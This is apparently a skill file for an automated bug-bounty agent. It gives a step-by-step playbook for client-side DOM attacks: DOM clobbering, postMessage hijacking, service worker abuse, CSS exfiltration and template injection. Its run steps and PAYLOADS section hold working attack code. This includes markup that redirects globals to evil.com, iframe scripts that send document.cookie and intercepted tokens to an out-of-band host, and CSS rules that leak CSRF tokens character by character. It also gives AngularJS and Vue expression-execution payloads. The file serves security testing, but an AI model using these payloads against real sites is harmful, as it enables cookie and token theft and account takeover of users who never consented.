---
name: hunt-dom
description: "Hunt client-side DOM vulnerabilities — DOM Clobbering (overwrite JS globals via HTML injection), PostMessage hijacking (missing origin check), Service Worker abuse (intercept requests from same-origin script), CSS Injection/Exfiltration (attribute selectors → token char-by-char via OOB), client-side template injection, dangerouslySetInnerHTML. Grounded in named public research: Gareth Heyes / PortSwigger DOM-clobbering + DOM-Invader, Michał Bentkowski DOMPurify clobbering bypasses, jQuery htmlPrefilter XSS (CVE-2020-11022 / CVE-2020-11023), d0nut CSS-exfil research. Use when hunting DOM-XSS, client-side auth bypass, or token exfiltration without server-side interaction."
sources: portswigger_research, hackerone_public, github_security_advisories
report_count: 14
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "user bio / display name / comment / markdown preview / SVG upload / CMS rich-text (markup injection)"
  - "*/sso/* */embed/* */widget/* */oauth/* /sdk.js pay/checkout iframes (postMessage)"
  - "/sw.js /service-worker.js /firebase-messaging-sw.js /ngsw-worker.js (service workers)"
  - "?theme= custom-css profile field email-template editor style= passthrough (CSS injection)"
  - "dangerouslySetInnerHTML / v-html= / [innerHTML]= / .html() in JS bundles"
requires:
  - "client-side rendering with user-controlled input reaching a DOM sink"
skip_if:
  - "target is entirely server-rendered with no JS interaction and no markup injection points"
related_skills:
  hunt-xss: "DOM Clobbering → DOM-XSS; dangerouslySetInnerHTML → stored XSS"
  hunt-cors: "postMessage origin check bypasses complement CORS checks"
  hunt-csrf: "CSS exfil of CSRF token → fire CSRF"
  hunt-ato: "postMessage token theft or SW credential intercept → ATO"

## CONTEXT

- DOM attacks execute in victim's browser — WAFs and server-side filters do not apply
- PostMessage missing-origin-check = cross-origin token theft with no XSS needed
- jQuery < 3.5.0 `.html()`/`.append()` self-mutates attacker HTML to execute (CVE-2020-11022/11023)
- Service Worker survives tab close — persistent credential capture (Critical)
- CSS exfil bypasses CSP that blocks scripts but NOT if `img-src`/`style-src` restrict external origins
- SW script URL MUST be same-origin — no header enables cross-origin SW script registration
- `Service-Worker-Allowed` only widens scope, not script origin

## GRAPH

### 1. IDENTIFY_INJECTION_SURFACE
type: act
action: "Map all markup injection points and client-side rendering sinks"
run: |
  # Find dangerouslySetInnerHTML / v-html / [innerHTML] / .html() in JS bundles
  grep -rnE "dangerouslySetInnerHTML|v-html=|\[innerHTML\]=|\.html\(" recon/$TARGET/ --include="*.js" 2>/dev/null
  # Find postMessage handlers
  grep -rnE "addEventListener\(\s*['\"]message['\"]|onmessage\s*=" recon/$TARGET/ --include="*.js" 2>/dev/null
  # Find service workers
  curl -s "https://$TARGET/" | grep -iE "serviceWorker\.register|navigator\.serviceWorker"
  for p in sw.js service-worker.js firebase-messaging-sw.js ngsw-worker.js; do
    curl -s -o /dev/null -w "%{http_code} $p\n" "https://$TARGET/$p"
  done
  # Check jQuery version for CVE-2020-11022/11023
  curl -s "https://$TARGET/" | grep -oiE "jquery[/-]([0-9.]+)" | head -1
→ 2. DOM_CLOBBERING

### 2. DOM_CLOBBERING
type: probe
action: "Test if markup-only injection can overwrite JS globals that reach a sink"
run: |
  # Check for clobberable globals in browser console:
  # const susp = ['config','settings','options','appConfig','init','data','user',
  #   'token','csrf','nonce','baseUrl','apiUrl','cdn','redirect','next','debug'];
  # susp.forEach(k => { const v=window[k]; if(v&&(v instanceof Element||v instanceof HTMLCollection)) console.log('[CLOBBERED]',k,v); });
  # Source review: find globals fed into sinks
  curl -s "https://$TARGET/" | grep -nE \
    "document\.(getElementById|baseURI)|window\.[A-Za-z_]+\.(url|src|href|html|cmd)|location\s*=\s*[A-Za-z_]|\.innerHTML\s*=|eval\(|new Function\(|\.src\s*="
  # Test payloads (markup, no <script>):
  # Single-level: <a id="config" href="https://evil.com">
  # Nested: <form id="a"><input id="b" name="c" value="clobbered"></form>
  # baseURI hijack: <base href="https://evil.com/">
  # jQuery < 3.5.0: <style><style /><img src=x onerror=alert(document.domain)>
pass: "clobbered value reaches a sink (location/innerHTML/eval/script.src) and executes" → 9. WRITE_FINDING
fail: "no clobberable global reaches a sink" → 3. POSTMESSAGE_LISTENER
note: "DOM-Invader (Burp) has dedicated clobbering scanner. A clobberable global that never reaches a sink = no impact"

### 3. POSTMESSAGE_LISTENER
type: probe
action: "Find message handlers with no origin check and test driving them from attacker page"
run: |
  # Find handlers WITHOUT origin check
  grep -rnE "addEventListener\(\s*['\"]message['\"]" recon/$TARGET/ --include="*.js" 2>/dev/null \
    | grep -vE "\.origin\b"
  # Check where event.data goes (+/- 20 lines): innerHTML/eval/location/token store?
  # Find senders leaking secrets to '*'
  grep -rnE "postMessage\([^,]+,\s*['\"]\*['\"]\)" recon/$TARGET/ --include="*.js" 2>/dev/null
  # PoC: host on attacker.com, iframe target, push message:
  # <iframe id="f" src="https://TARGET/page-with-listener"></iframe>
  # <script>f.onload=()=>f.contentWindow.postMessage({type:'navigate',url:'javascript:...'},'*')</script>
pass: "handler processes attacker message → sink fires or secret captured on OOB" → 9. WRITE_FINDING
fail: "all handlers validate origin correctly" → 4. POSTMESSAGE_SENDER
note: "Partial checks (.indexOf, .endsWith, startsWith) are still vulnerable — bypass with target.com.evil.com or eviltarget.com"

### 4. POSTMESSAGE_SENDER
type: probe
action: "Capture secrets from senders using targetOrigin '*'"
run: |
  # PoC: frame target, listen for messages
  # <iframe id="f" src="https://TARGET/sso-or-widget" style="display:none"></iframe>
  # <script>addEventListener('message',e=>{if(/token|session|jwt|code=/i.test(JSON.stringify(e.data)))fetch('https://OOB/pm?d='+encodeURIComponent(JSON.stringify(e.data)))})</script>
pass: "token/secret captured from postMessage with targetOrigin '*'" → 9. WRITE_FINDING
fail: "no sensitive data in messages or proper targetOrigin" → 5. SERVICE_WORKER

### 5. SERVICE_WORKER
type: probe
action: "Check if a same-origin SW script can be registered to intercept all fetches"
run: |
  # Enumerate existing SWs and their scope
  curl -s "https://$TARGET/sw.js" | grep -iE "scope|addEventListener\('fetch'|caches"
  # Look for upload/route serving Content-Type: text/javascript on user content
  curl -s -D- "https://$TARGET/uploads/$ID" | grep -i content-type
  # Registration requires same-origin XSS + same-origin script URL:
  # navigator.serviceWorker.register('/uploads/evil-sw.js',{scope:'/'})
pass: "SW registered from same-origin script, intercepts fetch, OOB proof of credential capture" → 9. WRITE_FINDING
fail: "no same-origin JS upload path or SecurityError on register" → 6. CSS_INJECTION
note: "SW MUST be same-origin. Cross-origin SW URL throws SecurityError. Service-Worker-Allowed only widens scope. SW survives tab close = Critical persistence"

### 6. CSS_INJECTION
type: detect
action: "Check if attacker controls CSS and CSP allows external resource loads"
run: |
  # Read CSP header
  curl -sI "https://$TARGET/" | grep -i content-security-policy
  # If img-src/style-src/default-src restrict external origins → CSS exfil is dead
  # Inject test: style= or theme= param with "color:red" on known element
pass: "attacker controls CSS AND CSP allows external img/style loads" → 7. CSS_EXFIL
fail: "CSP blocks external resources or no CSS injection point" → 8. FRAMEWORK_SINKS

### 7. CSS_EXFIL
type: probe
action: "Leak attribute values char-by-char via CSS attribute selectors + url() to OOB"
run: |
  # Generate CSS exfil for CSRF token / API key / nonce:
  # input[name="csrf"][value^="a"] { background: url(https://OOB/c?p=0&c=a); }
  # input[name="csrf"][value^="b"] { background: url(https://OOB/c?p=0&c=b); }
  # For multi-position: use recursive @import (d0nut technique)
  python3 -c "
  import string
  chars = string.ascii_letters + string.digits + '-_'
  for c in chars:
      print(f'input[name=\"csrf\"][value^=\"{c}\"]{{background:url(https://OOB/c?p=0&c={c})}}')" > /tmp/css_exfil.css
pass: "OOB callbacks received per correct character forming real token" → 9. WRITE_FINDING
fail: "no OOB callbacks" → 8. FRAMEWORK_SINKS
note: "Proof is OOB hits, not rendered color. Then demonstrate using the leaked token in a CSRF request"

### 8. FRAMEWORK_SINKS
type: probe
action: "Test dangerouslySetInnerHTML (React) and client-side template injection (Angular/Vue)"
run: |
  # dangerouslySetInnerHTML — trace if user data reaches it without DOMPurify
  curl -s "https://$TARGET/_next/static/chunks/pages/index.js" | grep -oP 'dangerouslySetInnerHTML.{0,120}'
  # Client-side template injection:
  # {{7*7}} → 49 in live DOM (not raw HTML) = CSTI
  # AngularJS: {{constructor.constructor('alert(document.domain)')()}}
  # Vue: {{_c.constructor('alert(1)')()}}
  # Check for framework:
  grep -rnE "angular|vue|handlebars|mustache|nunjucks|alpinejs" recon/$TARGET/ --include="*.js" 2>/dev/null | head
pass: "user data reaches unsanitized innerHTML sink or CSTI evaluates expressions" → 9. WRITE_FINDING
fail: "all sinks sanitized" → 10. NOT_VULNERABLE

### 9. WRITE_FINDING
type: report
severity: "Critical (SW persistent ATO) / High (PostMessage→ATO, DOM Clobbering→DOM-XSS) / Medium (CSS exfil→CSRF chain)"
title: "DOM — {subclass} on {endpoint}"
evidence:
  - "DOM Clobbering: clobbered value reaching sink, XSS payload executes"
  - "PostMessage: OOB-confirmed token theft or sink-fired privileged action"
  - "Service Worker: OOB hit after tab close+reopen (persistence proof)"
  - "CSS Exfil: OOB callback per correct character + chained CSRF demo"
  - "CSTI/innerHTML: executed JS in victim context"
capture: |
  scripts/capture.sh <id> <method> <url>

### 10. NOT_VULNERABLE
type: report
severity: none
action: "No DOM vulnerability confirmed. Record tested sinks in brain."

## PAYLOADS

### dom_clobber
context: "Markup-only injection payloads (no <script>)"
values: |
  <a id="config" href="https://evil.com">
  <a id="config"></a><a id="config" name="url">
  <form id="a"><input id="b" name="c" value="clobbered"></form>
  <base href="https://evil.com/">
  <style><style /><img src=x onerror=alert(document.domain)>  (jQuery < 3.5.0 only)

### postmessage_poc_listener
context: "Drive a no-origin-check listener from attacker page"
values: |
  <iframe id="f" src="https://TARGET/page-with-listener"></iframe>
  <script>f.onload=()=>f.contentWindow.postMessage({type:'navigate',url:'javascript:fetch("https://OOB/x?c="+document.cookie)'},'*')</script>

### postmessage_poc_sender
context: "Capture secrets from sender using targetOrigin '*'"
values: |
  <iframe id="f" src="https://TARGET/sso-or-widget" style="display:none"></iframe>
  <script>addEventListener('message',e=>{if(/token|session|jwt/i.test(JSON.stringify(e.data)))fetch('https://OOB/pm?d='+encodeURIComponent(JSON.stringify(e.data)))})</script>

### css_exfil
context: "Attribute selector + url() per character position"
values: |
  input[name="csrf"][value^="a"] { background: url(https://OOB/c?p=0&c=a); }
  meta[name="csrf-token"][content^="a"] { background: url(https://OOB/c?m=a); }

### csti_probes
context: "Client-side template injection detection per framework"
values: |
  {{7*7}}          → 49 = Jinja2/Twig
  {{7*'7'}}        → 7777777 = Jinja2 (Python string repetition)
  {{constructor.constructor('alert(document.domain)')()}}  (AngularJS)
  {{_c.constructor('alert(1)')()}}  (Vue)

## VALIDATION

- **DOM Clobbering** — clobbered value must REACH a sink (XSS executes or app navigates to attacker URL). Clobberable global that never reaches a sink = no impact
- **PostMessage** — distinguish missing check from weak one; bypass weak checks from look-alike origin. Noisy message log alone is not proof — show token exfil or privileged action
- **CSS exfil** — OOB callback per correct character is the ONLY proof. Read CSP first: `img-src 'self'` kills it. Blocked `url()` looks identical to success in DevTools
- **Service Worker** — same-origin script only. Prove persistence: close tabs → reopen → fresh OOB hit without XSS re-fire
- **General** — unique per-test markers so OOB hits are attributable; body-diff rendered DOM not raw HTML

## CHAINS

| DOM finding | Chain to | Impact |
|---|---|---|
| DOM Clobbering → clobbered URL into script.src/location | DOM-XSS under markup-only injection | High / auth bypass |
| PostMessage no/weak origin check (listener) | data → innerHTML/eval/location sink | DOM-XSS → ATO |
| PostMessage targetOrigin:'*' sender | any framing page reads token/auth code | Cross-origin token theft |
| CSS exfil (OOB-confirmed) | leak CSRF token → fire CSRF | CSRF chain (Medium+) |
| Same-origin Service Worker via XSS | intercept all in-scope fetch + auth headers | Persistent ATO (Critical) |
| dangerouslySetInnerHTML, no sanitizer | stored DOM-XSS | XSS → ATO |

## REFERENCES

- Gareth Heyes / PortSwigger: DOM clobbering topic + DOM-Invader scanner — technique provenance for clobbering attacks
- Michał Bentkowski (Securitum): DOMPurify clobbering & mXSS bypasses — sanitizer bypass research
- CVE-2020-11022 / CVE-2020-11023: jQuery < 3.5.0 htmlPrefilter self-closing-tag XSS via .html()/.append()
- d0nut: CSS Injection Attacks / Stealing Data With CSS — sequential @import recursion for multi-position exfil
- PortSwigger: DOM-based open redirection — client-side sink patterns
